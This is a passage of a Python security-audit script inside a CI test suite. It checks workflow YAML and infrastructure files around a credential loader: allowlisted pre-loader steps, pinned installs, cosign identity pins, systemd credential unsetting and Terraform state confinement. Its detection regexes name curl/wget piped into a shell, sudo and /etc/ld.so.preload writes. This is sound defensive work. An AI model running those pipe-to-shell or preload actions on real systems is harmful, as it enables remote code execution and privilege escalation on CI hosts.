        k = str(raw_k)
        if k.lower() in G8I_STRUCTURAL_KEYS and k != k.lower():
            bad_list.append("%s cause=mixed_case_yaml_key (%s) — structural YAML keys must be lowercase" % (where, k))

def _g8i_check_env(env_obj, where, allowed_doppler, bad_list):
    if env_obj is None:
        return
    if not isinstance(env_obj, dict):
        bad_list.append("%s cause=env_not_dict (%r) — env: must be a mapping" % (where, type(env_obj).__name__))
        return
    for raw_k in env_obj:
        k = str(raw_k)
        ku = k.upper()
        if ku in G8I_FORBIDDEN_ENV_EXACT or ku.startswith(G8I_FORBIDDEN_ENV_PREFIXES):
            bad_list.append("%s cause=env_steering_key (%s) — forbidden steering env key before loader (ADR-241 S5)" % (where, k))
        elif ku.startswith("DOPPLER_") or ku.startswith("DOPPLER-"):
            if k not in allowed_doppler:
                bad_list.append("%s cause=env_steering_key (%s) — unapproved DOPPLER_* env key before loader (ADR-241 S5)" % (where, k))

def _strip_sh_comment(line, in_sq=False, in_dq=False, in_ansic=False, after_sep=True):
    """Strip unquoted shell comments (# at BOL or after unescaped whitespace/;&|()) carrying quote state across lines."""
    if not in_sq and not in_dq and not in_ansic and "#" not in line and "'" not in line and '"' not in line:
        return line, False, False, False
    i, n = 0, len(line)
    while i < n:
        c = line[i]
        if in_sq:
            if c == "'":
                in_sq = False
                after_sep = False
            i += 1
        elif in_ansic:
            if c == "\\" and i + 1 < n:
                i += 2
            elif c == "'":
                in_ansic = False
                after_sep = False
                i += 1
            else:
                i += 1
        elif in_dq:
            if c == "\\" and i + 1 < n:
                i += 2
            elif c == '"':
                in_dq = False
                after_sep = False
                i += 1
            else:
                i += 1
        else:
            if c == "\\" and i + 1 < n:
                after_sep = False
                i += 2
            elif c == "$" and i + 1 < n and line[i + 1] == "'":
                in_ansic = True
                after_sep = False
                i += 2
            elif c == "'":
                in_sq = True
                after_sep = False
                i += 1
            elif c == '"':
                in_dq = True
                after_sep = False
                i += 1
            elif c == "#" and after_sep:
                return line[:i], False, False, False
            else:
                after_sep = c in " \t;&|()"
                i += 1
    return line, in_sq, in_dq, in_ansic

def _has_odd_trailing_backslash(s):
    return (len(s) - len(s.rstrip("\\"))) % 2 == 1

def _g8_logical_lines(run_text):
    """Unified multi-line quote-aware comment stripper + backslash/pipe continuation joiner for G8i & G8j."""
    joined = []
    parts = []
    in_sq = in_dq = in_ansic = False
    pending_pipe = False
    next_after_sep = True
    for l in str(run_text or "").split("\n"):
        cur_after_sep = next_after_sep
        next_after_sep = True
        if not parts and not in_sq and not in_dq and not in_ansic:
            st = l.lstrip()
            if not st or st.startswith("#"):
                continue
        code, in_sq, in_dq, in_ansic = _strip_sh_comment(l, in_sq, in_dq, in_ansic, after_sep=cur_after_sep)
        rs = code.rstrip()
        if pending_pipe and not rs and not (in_sq or in_dq or in_ansic):
            continue
        if in_sq or in_dq or in_ansic:
            parts.append(code)
            parts.append("\n")
        elif _has_odd_trailing_backslash(rs):
            head = rs[:-1]
            parts.append(head)
            parts.append(" ")
            next_after_sep = (
                cur_after_sep if not head
                else (head[-1] in " \t;&|()" and not _has_odd_trailing_backslash(head[:-1]))
            )
            h_rs = head.rstrip()
            if h_rs.endswith("|&") or (h_rs.endswith("|") and not h_rs.endswith("||")):
                pending_pipe = True
        elif rs.endswith("|&") or (rs.endswith("|") and not rs.endswith("||")):
            parts.append(rs)
            parts.append(" ")
            pending_pipe = True
        else:
            pending_pipe = False
            parts.append(code)
            full = "".join(parts).strip()
            parts = []
            if full:
                joined.append(full)
    if parts:
        full = "".join(parts).strip()
        if full:
            joined.append(full)
    return joined

g8i_bad = []
g8i_checked_jobs = []
g8i_loader_jobs = []
g8i_seen_runs = set()
g8i_bridge_used = False
if parse_err:
    g8i_bad.append("cause=parse_err (%r) — malformed or duplicate-key YAML refused" % (parse_err[:4],))

for j in jobs:
    raw_d = raw_doc(j.rel, docs[j.rel][1])
    rsteps = raw_steps(j)
    l_idx = [i for i, st in enumerate(rsteps) if isinstance(st, dict) and is_loader(st.get("uses"))]
    m_idx = [i for i, st in enumerate(rsteps)
             if isinstance(st, dict) and g7f_is_comp(st.get("uses"))
             and str((st.get("with") or {}).get("doppler-project", "")) == G7F_BROAD]
    if not l_idx and not m_idx:
        continue
    g8i_checked_jobs.append(j.id)
    if l_idx:
        g8i_loader_jobs.append(j.id)
    wf = os.path.basename(j.rel)
    jid = j.name
    prot = set(l_idx + m_idx)
    last_prot = max(prot)
    # Layer 3: workflow/job structural key case, defaults.run.shell, container, and env
    job_obj = (raw_d.get("jobs") or {}).get(jid) if isinstance(raw_d.get("jobs"), dict) else {}
    _g8_check_structural_case(raw_d, "%s workflow" % wf, g8i_bad)
    _g8_check_structural_case(job_obj, "%s::%s job" % (wf, jid), g8i_bad)
    if isinstance(job_obj, dict) and job_obj.get("container") is not None:
        g8i_bad.append("%s::%s cause=container_not_allowed — loader/broad-mint jobs must not declare job.container:" % (wf, jid))
    for scope_lbl, scope_obj in (("workflow", raw_d), ("job", job_obj)):
        if isinstance(scope_obj, dict):
            defs = scope_obj.get("defaults")
            if defs is not None and not isinstance(defs, dict):
                g8i_bad.append("%s::%s %s cause=defaults_not_dict (%r)" % (wf, jid, scope_lbl, type(defs).__name__))
            elif isinstance(defs, dict):
                _g8_check_structural_case(defs, "%s::%s %s.defaults" % (wf, jid, scope_lbl), g8i_bad)
                drun = defs.get("run")
                if drun is not None and not isinstance(drun, dict):
                    g8i_bad.append("%s::%s %s cause=defaults_run_not_dict (%r)" % (wf, jid, scope_lbl, type(drun).__name__))
                elif isinstance(drun, dict):
                    _g8_check_structural_case(drun, "%s::%s %s.defaults.run" % (wf, jid, scope_lbl), g8i_bad)
                    def_sh = drun.get("shell")
                    if def_sh not in (None, "bash"):
                        g8i_bad.append("%s::%s %s defaults.run.shell cause=step_shell_not_allowed (%r)" % (wf, jid, scope_lbl, def_sh))
            _g8i_check_env(scope_obj.get("env"), "%s::%s %s.env" % (wf, jid, scope_lbl), set(), g8i_bad)
    # Inspect all steps through last_prot
    job_seen_pre_runs = set()
    for i in range(last_prot + 1):
        st = rsteps[i]
        if not isinstance(st, dict):
            g8i_bad.append("%s::%s step[%d] cause=step_not_dict (%r)" % (wf, jid, i, type(st).__name__))
            continue
        _g8_check_structural_case(st, "%s::%s step[%d]" % (wf, jid, i), g8i_bad)
        sname = str(st.get("name") or "")
        triple = (wf, jid, sname)
        allowed_dp = set() if i in prot else G8I_ALLOWED_PRE_DOPPLER_ENV.get(triple, set())
        _g8i_check_env(st.get("env"), "%s::%s step[%d] (%s)" % (wf, jid, i, sname), allowed_dp, g8i_bad)
        if i in prot:
            continue
        if "uses" in st:
            u = str(st.get("uses") or "").strip()
            if u == "./.github/actions/cf-tunnel-ssh-bridge":
                g8i_bridge_used = True
            allowed_u = G8I_ALLOWED_USES | G8I_JOB_SCOPED_USES.get((wf, jid), set())
            if u not in allowed_u:
                g8i_bad.append("%s::%s step[%d] (%s) cause=uses_not_allowlisted (%s) — move step after ./.github/actions/infra-credentials or update G8I_ALLOWED_USES / G8I_JOB_SCOPED_USES in tests/scripts/test-infra-privileged-tier-census.sh with security review (ADR-241 S5)" % (wf, jid, i, sname, u))
        if "run" in st:
            if triple not in G8I_ALLOWED_PRE_RUNS:
                g8i_bad.append("%s::%s step[%d] (%s) cause=run_not_allowlisted — move step after ./.github/actions/infra-credentials or update G8I_ALLOWED_PRE_RUNS in tests/scripts/test-infra-privileged-tier-census.sh with security review (ADR-241 S5)" % (wf, jid, i, sname))
            elif triple in job_seen_pre_runs:
                g8i_bad.append("%s::%s step[%d] (%s) cause=duplicate_pre_run — duplicate allow-listed pre-loader step name in one job" % (wf, jid, i, sname))
            else:
                job_seen_pre_runs.add(triple)
                g8i_seen_runs.add(triple)
            if st.get("shell") not in (None, "bash"):
                g8i_bad.append("%s::%s step[%d] (%s) cause=step_shell_not_allowed (%r) — pre-loader steps may only use default bash" % (wf, jid, i, sname, st.get("shell")))
            code_ls = _g8_logical_lines(st.get("run"))
            code_blob = "\n".join(code_ls)
            if re.search(r"\bGITHUB_ENV\b", code_blob):
                g8i_bad.append("%s::%s step[%d] (%s) cause=github_env_write — pre-loader step writes GITHUB_ENV" % (wf, jid, i, sname))
            if re.search(r"\bGITHUB_PATH\b", code_blob):
                if triple not in G8I_GITHUB_PATH_STEPS:
                    g8i_bad.append("%s::%s step[%d] (%s) cause=github_path_write — GITHUB_PATH write outside reviewed pinned Doppler CLI install" % (wf, jid, i, sname))
                else:
                    senv = st.get("env") if isinstance(st.get("env"), dict) else {}
                    spin = (str(senv.get("DOPPLER_CLI_VERSION")), str(senv.get("DOPPLER_CLI_SHA256")))
                    gp_lines = [l for l in code_ls if re.search(r"\bGITHUB_PATH\b", l)]
                    gp_exact_ok = bool(gp_lines) and all(
                        re.match(r'''^(?:echo|printf\s+'%s\\n')\s+"(?:\$d|\$\{RUNNER_TEMP:\?\}/doppler-cli)"\s*>>\s*"\$GITHUB_PATH"$''', l)
                        for l in gp_lines)
                    if (not gp_exact_ok or "/doppler-cli" not in code_blob or "RUNNER_TEMP" not in code_blob
                            or "sha256sum -c" not in code_blob
                            or (CHECK_GIT and _g8i_loader_pin is None)
                            or (_g8i_loader_pin is not None and spin != _g8i_loader_pin)):
                        g8i_bad.append("%s::%s step[%d] (%s) cause=github_path_write — pinned Doppler CLI install invariants failed (pin=%r want=%r gp=%r)" % (wf, jid, i, sname, spin, _g8i_loader_pin, gp_lines))
            if re.search(r"(?:^|[;&|(\s])(?:/[\w./-]*/)?sudo(?:\s|$)", code_blob, re.M):
                g8i_bad.append("%s::%s step[%d] (%s) cause=sudo_invoked — sudo forbidden before loader" % (wf, jid, i, sname))
            if "/etc/ld.so.preload" in code_blob:
                g8i_bad.append("%s::%s step[%d] (%s) cause=ld_so_preload — /etc/ld.so.preload forbidden before loader" % (wf, jid, i, sname))
            if (any(re.search(r"\b(?:curl|wget)\b.*\|.*\b(?:bash|sh|dash|zsh)\b", ln, re.S) for ln in code_ls)
                    or re.search(r"(?:^|[;&|(\s])(?:bash|sh|dash|zsh|source|\.)(?:\s+-\S+)*\s+<\(\s*(?:curl|wget)\b", code_blob, re.M)):
                g8i_bad.append("%s::%s step[%d] (%s) cause=pipe_to_shell — remote pipe/proc-subst to shell forbidden before loader" % (wf, jid, i, sname))
            if triple == ("scheduled-terraform-drift.yml", "heartbeat-live-reconcile", "Install dependencies"):
                bad_set = [l for l in code_ls if l.startswith("set ") and not re.match(r"^set\s+(?:-[euox]+|-[euox]*o\s+pipefail)(?:\s+(?:-[euox]+|-o\s+pipefail))*$", l)]
                non_set = [l for l in code_ls if not l.startswith("set ")]
                if (bad_set or not non_set
                        or not all(re.match(r"^npm\s+ci(?:\s+--[A-Za-z0-9-]+)*$", l) and "--ignore-scripts" in l.split() for l in non_set)):
                    g8i_bad.append("%s::%s step[%d] (%s) cause=npm_missing_ignore_scripts (%r) — heartbeat-live-reconcile must run npm ci --ignore-scripts only" % (wf, jid, i, sname, bad_set + non_set))

# Static audit of the single allow-listed pre-loader local composite (cf-tunnel-ssh-bridge).
_bridge_candidates = [os.path.join("actions", "cf-tunnel-ssh-bridge", fn) for fn in ("action.yml", "action.yaml")]
_bridge_present = [p for p in _bridge_candidates if p in docs]
if (g8i_bridge_used or CHECK_GIT) and not _bridge_present:
    g8i_bad.append("actions/cf-tunnel-ssh-bridge cause=bridge_missing — referenced pre-loader composite action not found in scanned docs")
for _bridge_rel in _bridge_present:
    _braw = raw_doc(_bridge_rel, docs[_bridge_rel][1])
    _g8_check_structural_case(_braw, _bridge_rel, g8i_bad)
    _bruns = _braw.get("runs") if isinstance(_braw.get("runs"), dict) else {}
    _g8_check_structural_case(_bruns, "%s.runs" % _bridge_rel, g8i_bad)
    _bsteps = _bruns.get("steps")
    if _bruns.get("using") != "composite" or not isinstance(_bsteps, list) or not _bsteps:
        g8i_bad.append("%s cause=bridge_not_composite (using=%r steps_type=%s)" % (_bridge_rel, _bruns.get("using"), type(_bsteps).__name__))
        continue
    for _bi, _bst in enumerate(_bsteps):
        if not isinstance(_bst, dict):
            g8i_bad.append("%s step[%d] cause=step_not_dict (%r)" % (_bridge_rel, _bi, type(_bst).__name__))
            continue
        _g8_check_structural_case(_bst, "%s step[%d]" % (_bridge_rel, _bi), g8i_bad)
        if "uses" in _bst:
            g8i_bad.append("%s step[%d] cause=bridge_uses_not_allowed (%r)" % (_bridge_rel, _bi, _bst.get("uses")))
        if _bst.get("shell") not in (None, "bash"):
            g8i_bad.append("%s step[%d] cause=step_shell_not_allowed (%r)" % (_bridge_rel, _bi, _bst.get("shell")))
        _g8i_check_env(_bst.get("env"), "%s step[%d]" % (_bridge_rel, _bi),
                       {"DOPPLER_TOKEN", "DOPPLER_PROJECT", "DOPPLER_CONFIG"}, g8i_bad)

if len(g8i_checked_jobs) == 0:
    g8i_bad.append("cause=no_loader_jobs — zero loader or broad-mint jobs discovered")
if set(g8i_loader_jobs) != set(g1j_jobs):
    g8i_bad.append("cause=loader_set_mismatch checked=%d g1j=%d" % (len(g8i_loader_jobs), len(g1j_jobs)))
if CHECK_GIT:
    stale_g8i = sorted(G8I_ALLOWED_PRE_RUNS - g8i_seen_runs)
    if stale_g8i:
        g8i_bad.append("cause=stale_allowlist_entry (%r) — remove retired pre-loader entries from G8I_ALLOWED_PRE_RUNS" % (stale_g8i[:4],))
check("G8i: S5 pre-loader trust boundary — every step before a loader (or broad mint) uses closed SHA-pinned uses:, "
      "reviewed run: steps with static body invariants, and zero steering env keys [%d loader jobs; %d pre-loader runs]"
      % (len(g8i_loader_jobs), len(g8i_seen_runs)),
      len(g8i_checked_jobs) > 0 and set(g8i_loader_jobs) == set(g1j_jobs) and not g8i_bad,
      g8i_bad[:6])

# G8j (#13696 comment item 3) -- Repo-wide Doppler CLI tar `unset TAR_OPTIONS` guard across all CI YAML
# files enumerated by G1a (.github/workflows/*.y*ml and .github/actions/**/action.y*ml). Single owner
# of `unset TAR_OPTIONS` adjacency; excludes apps/web-platform/infra/cloud-init*.yml (pinned separately).
TAR_SITES_FLOOR = 13 if CHECK_GIT else 1
_G8J_TAR_RE = re.compile(r"(?:^|[;&|(\s])(?:/[\w./-]*/)?tar(?:\s|$)")
g8j_sites = 0
g8j_bad = []
for rel, (doc, text) in sorted(docs.items()):
    raw = raw_doc(rel, text)
    step_groups = []
    if rel.startswith("actions" + os.sep):
        step_groups.append((rel, (raw.get("runs") or {}).get("steps") or []))
    elif rel.startswith("workflows" + os.sep):
        for jid, jb in ((raw.get("jobs") or {}).items()):
            if isinstance(jb, dict):
                step_groups.append(("%s::%s" % (rel, jid), jb.get("steps") or []))
    for where, st_list in step_groups:
        for si, st in enumerate(st_list or []):
            if not isinstance(st, dict) or "run" not in st:
                continue
            run_s = str(st.get("run") or "")
            if "tar" not in run_s or "doppler" not in run_s.lower():
                continue
            logical = _g8_logical_lines(run_s)
            body_l = "\n".join(logical).lower()
            is_dp_dl = ("dopplerhq/cli" in body_l or "doppler_cli_version" in body_l or "doppler.tar.gz" in body_l)
            for k, ln in enumerate(logical):
                if _G8J_TAR_RE.search(ln) and ("doppler" in ln.lower() or is_dp_dl):
                    g8j_sites += 1
                    if not re.match(r"^tar\s+", ln) or k == 0 or logical[k - 1] != "unset TAR_OPTIONS":
                        prev = logical[k - 1] if k > 0 else "<start>"
                        g8j_bad.append("%s step[%d] cause=missing_unset_tar_options (prev=%r line=%r) — place 'unset TAR_OPTIONS' as the immediately preceding non-comment line before 'tar ...'" % (where, si, prev[:60], ln[:80]))
if g8j_sites < TAR_SITES_FLOOR:
    g8j_bad.append("cause=tar_sites_floor (found=%d floor=%d) — Doppler tar extract sites missing or detector narrowed" % (g8j_sites, TAR_SITES_FLOOR))
check("G8j: every CI Doppler CLI tar extraction runs `unset TAR_OPTIONS` immediately before `tar` [%d sites; floor %d]"
      % (g8j_sites, TAR_SITES_FLOOR),
      g8j_sites >= TAR_SITES_FLOOR and not g8j_bad,
      g8j_bad[:6])

# G8b (#13199 P3, R6/S5; #13626; #12158) -- every job that opts into r2-account-tokens, github-app-runtime-token,
# doppler-token-tf or inngest-flip-read-token has EXACTLY ONE loader step: every loader run writes the stand-ins
# (R2, App token, and the DOPPLER_TOKEN_TF stand-in) before its split, so a later loader step overwrites the
# delivered value. The opt-in inputs it guards include the R2 read token's doppler-token-r2-account-tokens. The
# population is the union of the four opt-in maps (G8k's inngest-flip-read-token map, #12158, included), asserted equal to the expected
# union, asserted EQUAL to the expected union as a set (not a count). Further clauses, each closing a
# way around the job walk: (ii) every loader step anywhere is spelled exactly G8_LOADER_CANON (a
# remote pin or a `..` path would run a different loader than the one this suite tests); (iii) no
# step passes an opt-in input to anything but the loader (a renamed copy); (iv) no composite action
# at ANY depth under actions/, other than the loader, uses the loader or carries its R2 names, read
# from parsed YAML. Reusable (workflow_call) workflows are walked as jobs already and are not banned. (v) every
# `with:` key of a loader step is byte-equal to an input the loader itself declares (#12158 PR 2, CTO ruling C11): a
# case variant, a look-alike letter (U+0131, U+017F, U+212A) and a typo are all refused, whichever way the runner would
# read them. The declared list comes from the loader's own `inputs:`; an empty list is a failure, not a pass.
g8b_pop = set(r2_optin) | set(g6_optin) | set(dtf_optin) | set(ifr_optin)
g8b_want = set(R2_OPTIN_EXPECTED) | set(G6_OPTIN_EXPECTED) | set(DTF_OPTIN_EXPECTED) | set(IFR_OPTIN_EXPECTED)
g8b_loader_doc = (docs.get(LOADER_REL) or ({}, ""))[0]
g8b_inputs = g8b_loader_doc.get("inputs") if isinstance(g8b_loader_doc, dict) else None
g8b_declared = set(g8b_inputs) if isinstance(g8b_inputs, dict) else set()
g8b_bad = [] if g8b_declared else ["the loader declares no inputs"]
for j in jobs:
    for st in raw_steps(j):
        u = str(st.get("uses") or "")
        if is_loader(u) and u != G8_LOADER_CANON:
            g8b_bad.append("%s spells the loader %r, not %s" % (j.id, u, G8_LOADER_CANON))
        w = st.get("with")
        if not is_loader(u) and any(with_ci(w, k) for k in G8_OPTIN_KEYS):
            g8b_bad.append("%s passes an opt-in input to %r, not the loader" % (j.id, u))
        # SE-1: the runner folds input-name case, so a non-canonical spelling is the same opt-in in a form every
        # byte-equal grep (runbook, review, the loader's own tests) misses; an unknown name is a silent no-op.
        if is_loader(u) and isinstance(w, dict):
            g8b_bad.extend("%s passes undeclared loader input %a" % (j.id, k) for k in w if k not in g8b_declared)
    if j.id in g8b_pop:
        k = sum(1 for st in raw_steps(j) if is_loader(st.get("uses")))
        if k != 1:
            g8b_bad.append("%s has %d loader steps" % (j.id, k))
for rel, (doc, text) in sorted(docs.items()):
    if not rel.startswith("actions/") or rel.startswith(G8_LOADER_TARGET + "/"):
        continue
    runs_ = doc.get("runs")
    for st in ((runs_.get("steps") or []) if isinstance(runs_, dict) else []):
        if isinstance(st, dict) and is_loader(st.get("uses")):
            g8b_bad.append("composite %s uses the loader" % rel)
    ins = doc.get("inputs")
    # with_ci() returns one entry per matching key (a bare `X:` yields [None]), so a non-empty list is "declared".
    if any(with_ci(ins, k) for k in G8_OPTIN_KEYS) or "CF_API_TOKEN_R2" in text:
        g8b_bad.append("composite %s carries the loader's R2 opt-in or names (a copy?)" % rel)
check("G8b: every opted-in job (r2-account-tokens, github-app-runtime-token, doppler-token-tf or inngest-flip-read-token) has exactly one loader step, every "
      "loader step is spelled %s and passes only inputs the loader declares, and no other action wraps or copies the loader "
      "[%d opted-in jobs, %d expected, %d declared inputs]" % (G8_LOADER_CANON, len(g8b_pop), len(g8b_want), len(g8b_declared)),
      g8b_pop == g8b_want and not g8b_bad,
      "missing=%s extra=%s %s" % (sorted(g8b_want - g8b_pop), sorted(g8b_pop - g8b_want), g8b_bad[:5]))

# G6s -- the verifier-side identity pin on the verify whose rc 0 hands out the key (CTO ruling (b),
# widened for #13471 dual-org soak: jikig-ai/soleur + soleur-ai/soleur).
# Every cosign verify inside ci-deploy.sh's verify_image_signature carries
# --certificate-github-workflow-ref=refs/heads/main and --certificate-github-workflow-repository=
# "$_wf_repo" enclosed inside `for _wf_repo in "${COSIGN_WORKFLOW_REPOSITORIES[@]}"; do ... done`
# (tracking do/done nesting depth, zero _wf_repo= reassignments), where COSIGN_WORKFLOW_REPOSITORIES
# is literally ("jikig-ai/soleur" "soleur-ai/soleur"), and its identity regexp has no `refs/tags` arm.
G6S_REL = os.path.join("apps", "web-platform", "infra", "ci-deploy.sh")
G6S_WANT_REPOS = ('readonly -a COSIGN_WORKFLOW_REPOSITORIES=("jikig-ai/soleur" "soleur-ai/soleur")')
g6s_path = os.path.join(REPO, G6S_REL)
g6s_bad, g6s_calls = [], 0
if os.path.isfile(g6s_path):
    g6s_text = open(g6s_path, encoding="utf-8", errors="replace").read()
    g6s_fm = re.search(r"^verify_image_signature\(\)\s*\{\n(.*?)^\}", g6s_text, re.M | re.S)
    def g6s_val(raw):
        v = raw.strip()
        if len(v) >= 2 and v[0] == v[-1] and v[0] in "'\"":
            v = v[1:-1]
        vm = re.fullmatch(r"\$\{?([A-Za-z_][A-Za-z0-9_]*)\}?", v)
        if not vm:
            return v
        defs = re.findall(r"^\s*(?:readonly\s+|local\s+|declare\s+-r\s+)?%s=(\S+)" % vm.group(1), g6s_text, re.M)
        if len(defs) != 1:
            return "\x00%d assignments of %s\x00" % (len(defs), vm.group(1))
        return g6s_val(defs[0])
    repo_arr_defs = re.findall(r"^\s*readonly\s+-a\s+COSIGN_WORKFLOW_REPOSITORIES=\([^\n]*\)\s*$", g6s_text, re.M)
    if len(repo_arr_defs) != 1 or repo_arr_defs[0].strip() != G6S_WANT_REPOS:
        g6s_bad.append("COSIGN_WORKFLOW_REPOSITORIES=%r (want exact %s)" % (repo_arr_defs, G6S_WANT_REPOS))
    if not g6s_fm:
        g6s_bad.append("no verify_image_signature() function")
    else:
        body = g6s_fm.group(1)
        if re.search(r"\b_wf_repo\s*=", body):
            g6s_bad.append("disallowed assignment to _wf_repo inside verify_image_signature")
        wf_loop_depth = 0
        in_wf_loop = False
        for ln in body.replace("\\\n", " ").split("\n"):
            stripped = ln.strip()
            if stripped.startswith("#"):
                continue
            code = ln.split("#", 1)[0]
            if re.search(r'\bfor\s+_wf_repo\s+in\s+"\$\{COSIGN_WORKFLOW_REPOSITORIES\[@\]\}"\s*;\s*do\b', code):
                in_wf_loop = True
                wf_loop_depth = 1
                continue
            if in_wf_loop:
                wf_loop_depth += len(re.findall(r'(?:^|[;\s])do(?=$|[;\s])', code))
                wf_loop_depth -= len(re.findall(r'(?:^|[;\s])done(?=$|[;\s])', code))
                if wf_loop_depth <= 0:
                    in_wf_loop = False
                    wf_loop_depth = 0
            if "#" in ln.split("--certificate", 1)[0] or "--certificate-identity" not in ln:
                continue
            g6s_calls += 1
            raw_flags = {fm.group(1): fm.group(2).strip().strip("\"'") for fm in
                         re.finditer(r"(--certificate-[a-z-]+)=(\"[^\"]*\"|'[^']*'|\S+)", ln)}
            if g6s_val(raw_flags.get("--certificate-github-workflow-ref", "")) != "refs/heads/main":
                g6s_bad.append("--certificate-github-workflow-ref=%r (want refs/heads/main)" % raw_flags.get("--certificate-github-workflow-ref"))
            if raw_flags.get("--certificate-github-workflow-repository") != "$_wf_repo" or not in_wf_loop:
                g6s_bad.append("--certificate-github-workflow-repository=%r in_wf_loop=%s (want $_wf_repo inside COSIGN_WORKFLOW_REPOSITORIES loop)"
                               % (raw_flags.get("--certificate-github-workflow-repository"), in_wf_loop))
            idv = g6s_val(raw_flags.get("--certificate-identity-regexp", raw_flags.get("--certificate-identity", "")))
            if not idv or "refs/tags" in idv or "\x00" in idv:
                g6s_bad.append("identity=%r (must resolve, with no refs/tags arm)" % idv[:120])
else:
    g6s_bad.append("%s not found" % G6S_REL)
check("G6s: every cosign verify in ci-deploy.sh verify_image_signature (the key decision) pins the caller's "
      "workflow ref to refs/heads/main and loops repository over exact (jikig-ai/soleur soleur-ai/soleur), with no refs/tags identity arm "
      "[%d verify calls]" % g6s_calls, g6s_calls >= 1 and not g6s_bad, g6s_bad[:5])

# G6u -- every systemd unit or drop-in that loads the web host's credential file unsets the
# key-read name (CTO ruling (f)). `UnsetEnvironment=` applies after EnvironmentFile=, so inngest,
# redis, vector and the monitors keep DOPPLER_TOKEN and never hold GITHUB_APP_DOPPLER_TOKEN. Only
# ci-deploy.sh (webhook.service loads no such file; it parses it) and the boot download need it.
G6U_LOAD = re.compile(r"^\s*EnvironmentFile=-?/etc/default/soleur-doppler-token\s*$", re.M)
G6U_UNSET = re.compile(r"^\s*UnsetEnvironment=(?:.*\s)?GITHUB_APP_DOPPLER_TOKEN(?:\s.*)?$", re.M)
g6u_loaders, g6u_bad = [], []
for base in [os.path.join(REPO, "apps", a, "infra") for a in
             (sorted(os.listdir(os.path.join(REPO, "apps"))) if os.path.isdir(os.path.join(REPO, "apps")) else [])]:
    if not os.path.isdir(base):
        continue
    for f in sorted(os.listdir(base)):
        fp = os.path.join(base, f)
        if not os.path.isfile(fp) or ".test." in f or f.endswith((".md", ".awk")):
            continue
        body = open(fp, encoding="utf-8", errors="replace").read()
        if G6U_LOAD.search(body):
            g6u_loaders.append(f)
            if not G6U_UNSET.search(body):
                g6u_bad.append(f)
check("G6u: every unit or drop-in that loads /etc/default/soleur-doppler-token also has "
      "UnsetEnvironment=GITHUB_APP_DOPPLER_TOKEN [%d loaders]" % len(g6u_loaders),
      (len(g6u_loaders) >= (8 if CHECK_GIT else 1)) and not g6u_bad, "loaders=%d missing=%s" % (len(g6u_loaders), g6u_bad[:8]))

# ── Guard 9 (#14331 PR C, ADR-320 decision 4 + CTO F12 ruling) ─────────────────────
#   G9a: repo-wide exact `(root, key)` set of Terraform roots backed by `soleur-terraform-state-pr-readable`
#        (populated by the unified single-pass `.tf`/`.tf.json`/`.tofu*`/`.tfbackend` walk above with
#        `git ls-files` totality & submodule refusal, plus `.github/` workflow `-backend-config` refusal)
#        and remote-state confinement.
#   G9b: closed `resource`/`data`/`variable`/`output`/top-level-block allowlist inside both PR-readable roots
#        (`sentry_key` allowed strictly at single non-multiplied address `sentry_key.bastion_identity` per CTO F12),
#        refusing `module`, `ephemeral`, `check`, `provisioner`, `.tf.json`, `.tofu*`, `*override*`, auto-loaded var files,
#        symlinks (incl. ancestor symlinks), subdirs (except non-symlink `.terraform/`), BOM, Unicode escapes,
#        block comments (`/*`), and heredocs (`<<`).
#   G9c: no workflow job without a literal main-only allowlisted-trigger Tier-B `environment:` (and no non-loader
#        composite action, composite helper script, or local action) may name a Tier-B state credential (incl. `TF_VAR_*`).
_G9_LBL = r'(?:[ \t\r\n]*"([^"\n]+)"|[ \t\r\n]+([A-Za-z_\u0080-\uffff][A-Za-z0-9_\u0080-\uffff-]*))'
G9_RES_OPEN = re.compile(r'^[ \t]*resource' + _G9_LBL + _G9_LBL + r'[ \t\r\n]*\{', re.M)
G9_DATA_OPEN = re.compile(r'^[ \t]*data' + _G9_LBL + _G9_LBL + r'[ \t\r\n]*\{', re.M)
G9_MOD_OPEN = re.compile(r'^[ \t]*module' + _G9_LBL + r'[ \t\r\n]*\{', re.M)
G9_VAR_OPEN = re.compile(r'^[ \t]*variable' + _G9_LBL + r'[ \t\r\n]*\{', re.M)
G9_OUT_OPEN = re.compile(r'^[ \t]*output' + _G9_LBL + r'[ \t\r\n]*\{', re.M)
G9_PROV_OPEN = re.compile(r'(?<![A-Za-z0-9_])provisioner' + _G9_LBL + r'[ \t\r\n]*\{', re.M)

# Git totality & submodule (160000) check on live repo (when CHECK_GIT holds).
if CHECK_GIT:
    try:
        _git_tf = subprocess.check_output(
            ["git", "-C", REPO, "ls-files", "--", "*.tf", "*.tf.json", "*.tofu", "*.tofu.json"],
            text=True, stderr=subprocess.DEVNULL,
        ).splitlines()
        for _tf in _git_tf:
            _tf_n = _tf.replace(os.sep, "/")
            if not _tf_n.startswith(".") and "/." not in _tf_n and _tf_n not in g9a_visited_files:
                g9a_errs.append("totality-miss:%s" % _tf_n)
        _git_stage = subprocess.check_output(
            ["git", "-C", REPO, "ls-files", "--stage"],
            text=True, stderr=subprocess.DEVNULL,
        ).splitlines()
        for _st in _git_stage:
            if _st.startswith("160000 "):
                g9a_errs.append("submodule:%s" % _st.split("\t", 1)[-1])
    except Exception as exc:
        g9a_errs.append("git-totality-err:%s" % type(exc).__name__)

# Workflow/action `-backend-config` refusal: no `.github/` YAML may name `soleur-terraform-state-pr-readable`.
for _rel, (_doc, _raw) in sorted(docs.items()):
    if any(PR_READABLE_STATE_BUCKET in sc for sc in _iter_yaml_scalars(_doc)):
        g9a_errs.append("wf-pr-readable-ref:%s" % _rel)

g9a_ok = (
    g9a_files_seen >= 1
    and not g9a_errs
    and g9a_pr_backends == G9_ALLOWED_PR_BACKENDS
    and g9a_remote_readers == G9_ALLOWED_REMOTE_READERS
)
_g9a_detail_parts = []
if g9a_errs:
    _g9a_detail_parts.append("errs=%s" % sorted(set(g9a_errs))[:6])
if g9a_pr_backends != G9_ALLOWED_PR_BACKENDS:
    _g9a_detail_parts.append("extra_be=%s missing_be=%s" % (
        sorted(g9a_pr_backends - G9_ALLOWED_PR_BACKENDS),
        sorted(G9_ALLOWED_PR_BACKENDS - g9a_pr_backends),
    ))
if g9a_remote_readers != G9_ALLOWED_REMOTE_READERS:
    _g9a_detail_parts.append("extra_rs=%s missing_rs=%s" % (
        sorted(g9a_remote_readers - G9_ALLOWED_REMOTE_READERS),
        sorted(G9_ALLOWED_REMOTE_READERS - g9a_remote_readers),
    ))
if g9a_files_seen < 1:
    _g9a_detail_parts.append("0 files scanned")
check("G9a: only `apps/web-platform/infra/sentry` and `infra/rundevoo-run` (exact keys) use `%s` as a backend, "
      "only `apps/web-platform/infra` reads Sentry remote state from it, and no workflow passes it via -backend-config "
